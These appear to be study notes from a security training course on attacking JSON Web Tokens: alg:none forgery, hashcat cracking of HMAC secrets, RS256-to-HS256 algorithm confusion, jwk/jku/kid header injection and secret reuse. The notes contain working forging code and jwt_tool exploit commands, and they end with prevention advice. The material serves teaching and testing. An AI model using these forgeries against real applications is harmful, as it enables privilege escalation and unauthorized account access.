# JWT Attacks

JSON Web Token: `header.payload.signature`, each part base64url-encoded JSON.

- Header: `alg` (HS256 symmetric, RS256 asymmetric, or `none`) and `typ`.
- Payload: claims such as `user`, `isAdmin`, `exp`, `iss`.
- Signature: covers header + payload with the signing key.

Stateless auth means the server trusts the claims once the signature verifies, so forging a valid token is privilege escalation.

Script: `brokenauth.py` (jwk / algorithm-confusion HS256 forger in this folder).

---

## Signature Verification Bypass

### Missing verification
The app never checks the signature. Edit the payload (`isAdmin: true`) and send, the signature can be anything.

### alg: none
Set header `alg` to `none` and drop the signature, but keep the trailing dot.

```
{"alg":"none","typ":"JWT"} . {"isAdmin":true} .
```

Forge with CyberChef (JWT Sign, algorithm None) or `jwt_tool -X a`. jwt_tool emits case variants (`none`, `None`, `NONE`, `nOnE`) to beat blacklists.

---

## Cracking the Signing Secret (HS*)

Symmetric algorithms (HS256/384/512) use a secret that may be guessable. Grab a token and crack with hashcat mode 16500:

```sh
echo -n '<JWT>' > jwt.txt
hashcat -m 16500 jwt.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
hashcat -m 16500 jwt.txt rockyou.txt --show
```

With the secret, re-sign a tampered token (jwt.io, CyberChef, or `jwt_tool -S hs256 -p <secret>`).

---

## Algorithm Confusion (RS256 to HS256)

The app verifies with the RSA public key but trusts the header `alg`. Send an HS256 token using the public key as the HMAC secret, the app verifies it with that same public key and accepts it.

Get the public key. If it is not published, recover it from two tokens:

```sh
git clone https://github.com/silentsignal/rsa_sign2n
cd rsa_sign2n/standalone/
docker build . -t sig2n
docker run --rm -it sig2n
# uv run jwt_forgery.py <JWT1> <JWT2>   # writes <hash>_65537_x509.pem, also emits HS256 tokens
```

Forge in CyberChef: JWT Sign, algorithm HS256, paste the x509 public key PEM into the secret field, and add a trailing newline after the key. PyJWT refuses an RSA key as an HMAC secret, so build the HMAC by hand (see `brokenauth.py`).

---

## Header Key Injection

### jwk (embedded key)
The app trusts a public key embedded in the header. Sign with your own key and attach its public half as `jwk`.

```sh
openssl genpkey -algorithm RSA -out priv.pem -pkeyopt rsa_keygen_bits:2048
openssl rsa -pubout -in priv.pem -out pub.pem
```

```python
from cryptography.hazmat.primitives import serialization
from jose import jwk
import jwt

pub = serialization.load_pem_public_key(open('pub.pem','rb').read())
jwk_dict = jwk.construct(pub, algorithm='RS256').to_dict()
token = jwt.encode({'user':'htb-stdnt','isAdmin':True},
                   open('priv.pem','rb').read(),
                   algorithm='RS256', headers={'jwk': jwk_dict})
```

### jku (key-set URL)
Header holds a URL to the JWK set. If it is not validated, host your own key set and point `jku` at it. Also a blind GET-based SSRF vector.

### x5c / x5u
Same as jwk / jku but carry a certificate (chain) instead of a raw key.

### kid
Key id used to locate the verification key. Depending on how it is handled: path traversal, SQL injection, even command injection.

---

## Reused Secret Across Apps

If two apps share a signing secret, a token from the low-privilege app is accepted by the other. Keep the higher-privilege claims (for example `role: moderator`) and replay it.

---

## Tools

`jwt_tool` (https://github.com/ticarpi/jwt_tool):

```sh
python3 jwt_tool.py <JWT>                               # decode, flags expiry
python3 jwt_tool.py <JWT> -X a -pc isAdmin -pv true     # alg:none + set claim
python3 jwt_tool.py <JWT> -C -d rockyou.txt             # crack HS secret
# -X exploits: a=alg:none  n=null sig  b=blank pw  s=spoof JWKS (-ju)  k=key confusion  i=inject jwk
```

Also hashcat `-m 16500`, jwt.io / jwt.lannysport.net, CyberChef (use an older build for JWT Sign).

---

## Prevention

Pin the expected algorithm server-side and reject others. Use a vetted library instead of custom handling. Allowlist `jku` / `x5u` hosts before fetching. Use a unique secret per app. Always set and check `exp`.
